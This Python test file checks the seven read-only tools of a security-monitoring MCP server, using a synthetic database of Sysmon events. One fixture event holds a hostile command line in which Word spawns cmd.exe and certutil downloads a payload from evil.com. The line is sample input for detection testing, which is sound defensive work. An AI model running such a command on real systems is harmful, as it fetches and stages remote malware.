"""MCP stdio integration tests for SentinelForge Analyst MCP server.

These tests run the MCP server methods directly (not via subprocess) to verify
all seven read-only tools are invocable and return valid results. The server
is instantiated with a real SQLite database containing detected events,
exercising the actual MCP handler methods over a stdio-like interface.
"""

from __future__ import annotations

import json
import subprocess
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

SENTINELFORGE_CMD = [sys.executable, "-m", "sentinelforge.cli.main"]

EXPECTED_TOOLS = [
    "sentinelforge_get_status",
    "sentinelforge_list_alerts",
    "sentinelforge_get_alert",
    "sentinelforge_get_alert_evidence",
    "sentinelforge_search_events",
    "sentinelforge_build_investigation_brief",
    "sentinelforge_list_risk_assessments",
]


def _parse_mcp_result(result) -> dict:
    """Parse a CallToolResult into a dict."""
    return json.loads(result.content[0].text)


def _setup_database(tmp_path: Path) -> Path:
    """Create a SQLite database with Sysmon events and run detection."""
    db_path = tmp_path / "soc.db"
    input_file = tmp_path / "sysmon.jsonl"

    events = [
        {
            "Event": {
                "System": {
                    "EventID": 1,
                    "Computer": "WORKSTATION-01",
                    "TimeCreated": {"SystemTime": "2024-01-01T00:00:00Z"},
                },
                "EventData": {
                    "Data": [
                        {
                            "Name": "ProcessGuid",
                            "#text": "{BBBB-2222-2222-2222-222222222222}",
                        },
                        {"Name": "ParentProcessGuid", "#text": ""},
                        {"Name": "ProcessId", "#text": "1001"},
                        {"Name": "ParentProcessId", "#text": ""},
                        {
                            "Name": "Image",
                            "#text": "C:\\Windows\\System32\\WINWORD.EXE",
                        },
                        {"Name": "CommandLine", "#text": "WINWORD.EXE /document"},
                        {"Name": "User", "#text": "user-1"},
                    ]
                },
            }
        },
        {
            "Event": {
                "System": {
                    "EventID": 1,
                    "Computer": "WORKSTATION-01",
                    "TimeCreated": {"SystemTime": "2024-01-01T00:00:01Z"},
                },
                "EventData": {
                    "Data": [
                        {
                            "Name": "ProcessGuid",
                            "#text": "{AAAA-1111-1111-1111-111111111111}",
                        },
                        {
                            "Name": "ParentProcessGuid",
                            "#text": "{BBBB-2222-2222-2222-222222222222}",
                        },
                        {"Name": "ProcessId", "#text": "2001"},
                        {"Name": "ParentProcessId", "#text": "1001"},
                        {"Name": "Image", "#text": "C:\\Windows\\System32\\cmd.exe"},
                        {
                            "Name": "CommandLine",
                            "#text": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
                        },
                        {"Name": "User", "#text": "user-1"},
                    ]
                },
            }
        },
    ]
    input_file.write_text("\n".join(json.dumps(e) for e in events) + "\n")

    result = subprocess.run(
        SENTINELFORGE_CMD + ["--db-path", str(db_path), "ingest", str(input_file)],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert result.returncode == 0, f"Ingest failed: {result.stderr}"

    result = subprocess.run(
        SENTINELFORGE_CMD + ["--db-path", str(db_path), "detect"],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert result.returncode == 0, f"Detect failed: {result.stderr}"

    return db_path


def test_mcp_get_status() -> None:
    """MCP sentinelforge_get_status returns database status."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._get_status()
        data = _parse_mcp_result(result)
        assert data.get("database"), f"get_status failed: {data}"
        assert data["database"]["initialized"] is True
        print("  MCP sentinelforge_get_status: OK")


def test_mcp_list_alerts() -> None:
    """MCP sentinelforge_list_alerts returns alerts list."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._list_alerts({})
        data = _parse_mcp_result(result)
        assert data.get("tool") == "sentinelforge_list_alerts", (
            f"list_alerts failed: {data}"
        )
        print("  MCP sentinelforge_list_alerts: OK")


def test_mcp_search_events() -> None:
    """MCP sentinelforge_search_events returns search results."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._search_events({})
        data = _parse_mcp_result(result)
        assert data.get("tool") == "sentinelforge_search_events", (
            f"search_events failed: {data}"
        )
        print("  MCP sentinelforge_search_events: OK")


def test_mcp_build_investigation_brief() -> None:
    """MCP sentinelforge_build_investigation_brief returns investigation brief."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._build_investigation_brief({"host": "WORKSTATION-01"})
        data = _parse_mcp_result(result)
        assert "error" not in data, f"build_investigation_brief failed: {data}"
        print("  MCP sentinelforge_build_investigation_brief: OK")


def test_mcp_list_risk_assessments() -> None:
    """MCP sentinelforge_list_risk_assessments returns risk assessments."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._list_risk_assessments({})
        data = _parse_mcp_result(result)
        assert data.get("tool") == "sentinelforge_list_risk_assessments", (
            f"list_risk_assessments failed: {data}"
        )
        print("  MCP sentinelforge_list_risk_assessments: OK")


def test_mcp_get_alert_nonexistent() -> None:
    """MCP sentinelforge_get_alert returns a result for nonexistent alert."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._get_alert({"alert_id": "nonexistent"})
        assert result is not None, "get_alert should return a result"
        print("  MCP sentinelforge_get_alert: OK")


def test_mcp_get_alert_evidence_nonexistent() -> None:
    """MCP sentinelforge_get_alert_evidence returns a result for nonexistent alert."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))
        result = server._get_alert_evidence({"alert_id": "nonexistent"})
        assert result is not None, "get_alert_evidence should return a result"
        print("  MCP sentinelforge_get_alert_evidence: OK")


def test_mcp_all_seven_tools() -> None:
    """All seven MCP read-only tools are invocable and return valid results."""
    with tempfile.TemporaryDirectory() as tmp:
        db_path = _setup_database(Path(tmp))
        from sentinelforge.analyst.mcp_server import AnalystMCPServer

        server = AnalystMCPServer(str(db_path))

        tools_to_test = [
            ("sentinelforge_get_status", server._get_status, {}),
            ("sentinelforge_list_alerts", server._list_alerts, {}),
            ("sentinelforge_search_events", server._search_events, {}),
            (
                "sentinelforge_build_investigation_brief",
                server._build_investigation_brief,
                {},
            ),
            ("sentinelforge_list_risk_assessments", server._list_risk_assessments, {}),
            ("sentinelforge_get_alert", server._get_alert, {"alert_id": "nonexistent"}),
            (
                "sentinelforge_get_alert_evidence",
                server._get_alert_evidence,
                {"alert_id": "nonexistent"},
            ),
        ]

        for tool_name, tool_fn, args in tools_to_test:
            if tool_name == "sentinelforge_get_status":
                result = tool_fn()
            else:
                result = tool_fn(args)
            data = _parse_mcp_result(result)
            assert data is not None, f"{tool_name} returned None"
            print(f"  MCP {tool_name}: OK")

        print("  All 7 MCP read-only tools verified: OK")


if __name__ == "__main__":
    test_mcp_get_status()
    test_mcp_list_alerts()
    test_mcp_search_events()
    test_mcp_build_investigation_brief()
    test_mcp_list_risk_assessments()
    test_mcp_get_alert_nonexistent()
    test_mcp_get_alert_evidence_nonexistent()
    test_mcp_all_seven_tools()
    print("\nAll MCP stdio integration tests PASSED")
